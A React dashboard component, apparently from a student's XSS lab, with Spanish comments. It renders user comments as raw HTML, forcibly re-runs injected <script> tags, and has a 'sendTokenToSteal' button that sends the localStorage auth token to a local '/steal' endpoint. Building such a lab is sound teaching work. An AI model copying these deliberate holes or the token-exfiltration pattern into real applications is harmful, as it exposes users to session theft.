import { useState, useEffect, useRef } from "react";

const styles = {
    page: {
        minHeight: "100vh",
        background: "#f3f4f6",
        display: "flex",
        alignItems: "center",
        justifyContent: "center",
        fontFamily: "sans-serif",
        padding: 16,
    },
    card: {
        background: "#fff",
        borderRadius: 10,
        boxShadow: "0 4px 16px rgba(0,0,0,0.10)",
        padding: "28px 24px",
        width: "100%",
        maxWidth: 560,
    },
    title: { margin: "0 0 6px", color: "#1a1a2e", fontSize: 24 },
    subtitle: { margin: "0 0 14px", color: "#6b7280", fontSize: 14 },
    welcome: {
        margin: "0 0 16px",
        color: "#111827",
        fontSize: 16,
        fontWeight: 600,
    },
    inputRow: {
        display: "flex",
        gap: 8,
        marginBottom: 12,
    },
    input: {
        flex: 1,
        padding: "9px 12px",
        borderRadius: 6,
        border: "1px solid #d1d5db",
        fontSize: 14,
        boxSizing: "border-box",
        outline: "none",
    },
    btn: {
        padding: "10px 14px",
        background: "#4f46e5",
        color: "#fff",
        border: "none",
        borderRadius: 6,
        fontSize: 14,
        fontWeight: 700,
        cursor: "pointer",
    },
    btnSecondary: {
        width: "100%",
        marginBottom: 14,
        padding: "10px",
        background: "#111827",
        color: "#fff",
        border: "none",
        borderRadius: 6,
        fontSize: 14,
        fontWeight: 700,
        cursor: "pointer",
    },
    info: {
        margin: "0 0 14px",
        color: "#065f46",
        background: "#ecfdf5",
        border: "1px solid #a7f3d0",
        borderRadius: 6,
        padding: "8px 12px",
        fontSize: 13,
    },
    list: {
        marginTop: 10,
        borderTop: "1px solid #e5e7eb",
        paddingTop: 10,
    },
    comment: {
        margin: "8px 0",
        padding: "8px 10px",
        border: "1px solid #e5e7eb",
        borderRadius: 6,
        background: "#fafafa",
    },
};

function Dashboard() {
        const [message, setMessage] = useState("");
        const [comment, setComment] = useState("");
        const [comments, setComments] = useState([]);
        const [status, setStatus] = useState("");
    const commentsRef = useRef(null);

    useEffect(() => {
        const token = localStorage.getItem("token") || "";

    fetch("http://localhost:4000/dashboard", {
    headers: {
        Authorization: "Bearer " + token
    }
    })
    .then(res => res.json())
    .then(data => setMessage(data.message));
}, []);

const addComment = () => {
    //  VULNERABLE A XSS
    if (!comment.trim()) return;
    setComments([...comments, comment]);
    setComment("");
};

const sendTokenToSteal = () => {
    const token = localStorage.getItem("token") || "";
    if (!token) {
        setStatus("No hay token en localStorage. Inicia sesion otra vez.");
        return;
    }

    fetch(`http://localhost:4000/steal?token=${encodeURIComponent(token)}`)
        .then(() => setStatus("Token enviado a /steal correctamente."))
        .catch(() => setStatus("No se pudo enviar el token a /steal."));
};

useEffect(() => {
    if (!commentsRef.current) return;

    // Reinsertar <script> para forzar ejecucion (solo para laboratorio XSS)
    const scripts = commentsRef.current.querySelectorAll("script");
    scripts.forEach((oldScript) => {
        const newScript = document.createElement("script");
        Array.from(oldScript.attributes).forEach((attr) => {
            newScript.setAttribute(attr.name, attr.value);
        });
        newScript.text = oldScript.textContent || "";
        oldScript.parentNode?.replaceChild(newScript, oldScript);
    });
}, [comments]);

return (
    <div style={styles.page}>
    <div style={styles.card}>
        <h2 style={styles.title}>Dashboard</h2>
        <p style={styles.subtitle}>Viera Quiñonez Jonathan.</p>
        <p style={styles.welcome}>{message}</p>

        <button style={styles.btnSecondary} onClick={sendTokenToSteal}>
            Probar envio de token a /steal
        </button>

        {status && <p style={styles.info}>{status}</p>}

        <div style={styles.inputRow}>
            <input
                style={styles.input}
                value={comment}
                placeholder="Escribe un comentario"
                onChange={e => setComment(e.target.value)}
            />
            <button style={styles.btn} onClick={addComment}>Agregar</button>
        </div>

        <div style={styles.list} ref={commentsRef}>
        {comments.map((c, i) => (
        <p key={i} style={styles.comment} dangerouslySetInnerHTML={{ __html: c }} />
        ))}
        </div>
    </div>
    </div>
);
}

export default Dashboard;

